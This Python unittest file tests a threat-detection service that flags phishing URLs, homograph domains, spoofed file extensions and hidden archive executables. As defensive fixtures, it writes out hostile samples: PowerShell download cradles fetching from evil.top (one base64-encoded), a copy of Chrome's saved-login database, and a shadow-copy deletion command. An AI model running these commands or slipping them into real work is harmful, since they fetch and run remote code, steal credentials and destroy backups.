import base64
import io
import unittest
from unittest.mock import patch
import zipfile

from backend.app.services.intelligence_engine import ThreatAnalyzer
from backend.app.services.osint_intelligence import LiveUrlIntel


class OsintAndDeepInspectionTests(unittest.TestCase):
    def setUp(self) -> None:
        self.analyzer = ThreatAnalyzer(enable_live_osint=False)

    def test_url_shortener_and_credential_at_deception_are_flagged(self) -> None:
        analysis = self.analyzer.analyze_url("https://google.com@bit.ly/verify-account")
        self.assertIn("Credential '@' deception in URL", analysis["reasons"])
        self.assertIn("URL shortener hides final destination", analysis["reasons"])
        self.assertIn("High-risk credential or wallet lure path", analysis["reasons"])
        self.assertGreaterEqual(analysis["score"], 70)
        self.assertIn(analysis["risk_level"], {"suspicious", "malicious"})
        report = analysis["intelligence_report"]
        self.assertLess(report["safe_probability"], 40)
        self.assertGreater(len(report["community_reviews"]["victim_risk_signals"]), 0)

    def test_punycode_homograph_and_open_redirect_are_detected(self) -> None:
        analysis = self.analyzer.analyze_url("https://xn--pypal-4ve.com/login?next=https://evil.top/steal")
        self.assertTrue(any("Punycode" in r for r in analysis["reasons"]))
        self.assertIn("Open redirect parameter detected", analysis["reasons"])
        self.assertNotEqual(analysis["risk_level"], "safe")

    def test_trusted_url_includes_provenance_and_high_safe_probability(self) -> None:
        analysis = self.analyzer.analyze_url("https://github.com/fastapi/fastapi")
        self.assertEqual(analysis["risk_level"], "safe")
        report = analysis["intelligence_report"]
        self.assertEqual(report["provenance"]["belongs_to"], "GitHub, Inc. (Microsoft)")
        self.assertGreaterEqual(report["safe_probability"], 90)
        self.assertEqual(report["community_reviews"]["consensus"], "Community & Reputation Safe")

    def test_urlhaus_listed_url_escalates_to_malicious(self) -> None:
        live_analyzer = ThreatAnalyzer(enable_live_osint=True)
        fake_intel = LiveUrlIntel(
            resolved_ips=["198.51.100.42"],
            dns_resolved=True,
            tls_valid=False,
            domain_age_days=4,
            urlhaus_status="listed",
            urlhaus_threat="malware_download",
            urlhaus_tags=["exe", "stealer"],
            feeds_checked=["DNS/IP", "TLS", "URLhaus (abuse.ch)"],
        )
        with patch("backend.app.services.intelligence_engine.gather_live_url_intel", return_value=fake_intel):
            analysis = live_analyzer.analyze_url("https://fresh-dropper-example.top/payload")
        self.assertEqual(analysis["risk_level"], "malicious")
        self.assertGreaterEqual(analysis["score"], 85)
        self.assertEqual(analysis["intelligence_report"]["community_reviews"]["consensus"], "High Victim Risk — Do Not Trust")

    def test_file_extension_spoofing_and_download_cradle_are_flagged(self) -> None:
        spoofed_pe = b"MZ\x90\x00" + b"powershell -Command Invoke-WebRequest https://evil.top/a.exe"
        analysis = self.analyzer.analyze_file("invoice_2026.pdf", spoofed_pe)
        self.assertIn("Extension spoofing detected (magic bytes mismatch)", analysis["reasons"])
        self.assertIn("Remote download cradle detected", analysis["reasons"])
        self.assertGreaterEqual(analysis["score"], 80)
        self.assertEqual(analysis["risk_level"], "malicious")
        report = analysis["intelligence_report"]
        self.assertEqual(report["provenance"]["detected_file_type"], "Windows PE Executable (EXE/DLL)")
        self.assertTrue(report["provenance"]["extension_spoofed"])
        self.assertEqual(report["ai_research"]["filter_verdict"], "MALICIOUS")

    def test_zip_archive_with_hidden_executable_is_caught(self) -> None:
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("readme.txt", "open invoice")
            zf.writestr("invoice.pdf.exe", b"MZ\x90\x00payload")
        analysis = self.analyzer.analyze_file("documents.zip", buf.getvalue())
        self.assertIn("Archive contains executable, script, or VBA macro payload", analysis["reasons"])
        self.assertGreaterEqual(analysis["score"], 45)
        self.assertNotEqual(analysis["risk_level"], "safe")

    def test_encoded_powershell_and_infostealer_markers_are_caught(self) -> None:
        encoded = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('https://evil.top/a')".encode("utf-16le")).decode("ascii")
        payload = f"$cmd = '{encoded}'; copy '%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Login Data'; vssadmin delete shadows /all".encode("utf-8")
        analysis = self.analyzer.analyze_file("updater.ps1", payload)
        self.assertIn("Hidden Base64-encoded PowerShell payload detected", analysis["reasons"])
        self.assertIn("Credential or crypto-wallet infostealer markers detected", analysis["reasons"])
        self.assertIn("Ransomware shadow-copy deletion commands detected", analysis["reasons"])
        self.assertEqual(analysis["risk_level"], "malicious")

    def test_threatfox_and_external_form_post_escalate_url_with_ai_research(self) -> None:
        live_analyzer = ThreatAnalyzer(enable_live_osint=True)
        fake_intel = LiveUrlIntel(
            resolved_ips=["203.0.113.50"],
            dns_resolved=True,
            tls_valid=True,
            redirect_cross_domain=True,
            external_form_post=True,
            obfuscated_js_found=True,
            threatfox_status="listed",
            threatfox_malware="LummaStealer",
            web_research={"checked": True, "summary": "Reported phishing kit impersonating banking portal."},
            feeds_checked=["DNS/IP", "TLS", "HTTP Probe", "ThreatFox (abuse.ch)", "Web Research"],
        )
        with patch("backend.app.services.intelligence_engine.gather_live_url_intel", return_value=fake_intel):
            analysis = live_analyzer.analyze_url("https://verify-banking-portal.click/login")
        self.assertEqual(analysis["risk_level"], "malicious")
        self.assertIn("Listed in ThreatFox known IOC database", analysis["reasons"])
        self.assertIn("Credential form submits to an external domain", analysis["reasons"])
        ai_res = analysis["intelligence_report"]["ai_research"]
        self.assertEqual(ai_res["filter_verdict"], "MALICIOUS")
        self.assertIn("phishing kit", ai_res["where_found"])


if __name__ == "__main__":
    unittest.main()
